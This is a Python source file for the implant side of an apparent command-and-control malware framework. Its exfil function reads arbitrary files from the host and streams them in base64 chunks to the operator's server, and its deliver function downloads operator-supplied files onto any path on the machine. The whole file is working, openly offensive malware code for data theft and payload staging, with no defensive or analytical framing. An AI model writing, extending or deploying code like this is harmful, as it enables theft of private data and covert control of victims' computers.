"""Chunked file transfer handlers (implant side)."""
import base64
import hashlib
import math
import os

CHUNK = 512 * 1024  # must match server config chunk_size


def _sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


async def exfil(implant, path):
    """implant -> server: stream a file in chunks to /download."""
    path = os.path.expanduser(path)
    if not os.path.isfile(path):
        return "error", None, f"no such file: {path}"
    size = os.path.getsize(path)
    sha = _sha256(path)
    tid = hashlib.sha256(os.urandom(16)).hexdigest()[:32]
    total = max(1, math.ceil(size / CHUNK))
    idx = 0
    with open(path, "rb") as f:
        while True:
            data = f.read(CHUNK)
            if not data:
                break
            try:
                r = await implant.post("/download", {
                    "transfer_id": tid, "chunk_index": idx,
                    "total_chunks": total, "filename": os.path.basename(path),
                    "path": path, "size": size, "sha256": sha,
                    "data_b64": base64.b64encode(data).decode(),
                })
            except Exception as e:
                return "error", None, f"exfil chunk {idx} failed: {e}"
            if not r.get("ok"):
                return "error", None, \
                    f"server rejected chunk {idx}: {r.get('error')}"
            idx += 1
    return "success", {"transfer_id": tid, "size": size,
                       "sha256": sha, "chunks": idx}, None


async def deliver(implant, args):
    """server -> implant: pull chunks from /upload and write to dest_path."""
    dest = os.path.expanduser(args.get("dest_path", ""))
    if not dest:
        return "error", None, "dest_path required"
    tid = args.get("transfer_id")
    total = int(args.get("chunks_total", 0))
    os.makedirs(os.path.dirname(dest) or ".", exist_ok=True)
    written = 0
    idx = 0
    with open(dest, "wb") as f:
        while True:
            try:
                r = await implant.post("/upload",
                                       {"transfer_id": tid, "chunk_index": idx})
            except Exception as e:
                return "error", None, f"upload fetch failed: {e}"
            if not r.get("ok"):
                return "error", None, r.get("error", "transfer error")
            data = base64.b64decode(r.get("data_b64") or "")
            if not data:
                break
            f.write(data)
            written += len(data)
            idx += 1
            if not r.get("more"):
                break
            if idx > total + 10:
                return "error", None, "chunk counter exceeded (protocol desync)"
    return "success", {"dest": dest, "bytes": written, "chunks": idx,
                       "sha256": _sha256(dest)}, None
